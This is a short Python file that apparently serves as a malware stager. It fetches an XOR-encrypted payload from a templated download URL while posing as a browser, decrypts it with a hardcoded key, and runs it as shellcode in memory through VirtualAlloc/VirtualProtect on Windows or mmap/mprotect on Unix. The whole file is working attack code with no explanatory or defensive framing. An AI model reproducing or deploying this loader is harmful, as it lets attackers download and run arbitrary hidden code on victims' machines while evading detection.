import ctypes
import urllib.request
import sys

PAGE_SIZE = 4096
XOR_KEY = b"Sup3rS3cr3tK3y_2024!@#$%^&*()"


def xor_crypt(data, key):
    n = len(key)
    return bytes(data[i] ^ key[i % n] for i in range(len(data)))


def _align(n, a=PAGE_SIZE):
    return (n + a - 1) & ~(a - 1)


def load_shellcode(shellcode):
    if not shellcode:
        raise ValueError("empty shellcode")
    size = _align(len(shellcode))
    if sys.platform == "win32":
        k32 = ctypes.windll.kernel32
        k32.VirtualAlloc.restype = ctypes.c_void_p
        k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong]
        k32.VirtualProtect.restype = ctypes.c_bool
        k32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.POINTER(ctypes.c_ulong)]
        ptr = k32.VirtualAlloc(0, size, 0x1000 | 0x2000, 0x04)
        if not ptr:
            raise OSError("VirtualAlloc failed")
        ctypes.memmove(ptr, shellcode, len(shellcode))
        old = ctypes.c_ulong(0)
        if not k32.VirtualProtect(ptr, size, 0x20, ctypes.byref(old)):
            raise OSError("VirtualProtect failed")
        ctypes.CFUNCTYPE(None)(ptr)()
        return
    PROT_READ, PROT_WRITE, PROT_EXEC = 0x1, 0x2, 0x4
    MAP_PRIVATE = 0x02
    MAP_ANONYMOUS = 0x20 if sys.platform.startswith("linux") else 0x1000
    libc = ctypes.CDLL(None)
    libc.mmap.restype = ctypes.c_void_p
    libc.mmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_long]
    libc.mprotect.restype = ctypes.c_int
    libc.mprotect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
    ptr = libc.mmap(0, size, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0)
    if ptr == ctypes.c_void_p(-1).value:
        raise OSError("mmap failed")
    ctypes.memmove(ptr, shellcode, len(shellcode))
    if libc.mprotect(ptr, size, PROT_READ | PROT_EXEC) != 0:
        raise OSError("mprotect failed")
    ctypes.CFUNCTYPE(None)(ptr)()


if __name__ == "__main__":
    url = "@@DL_URL@@"
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=15) as r:
        encrypted = r.read()
    if not encrypted or encrypted[:1] == b"<":
        raise SystemExit(1)
    load_shellcode(xor_crypt(encrypted, XOR_KEY))
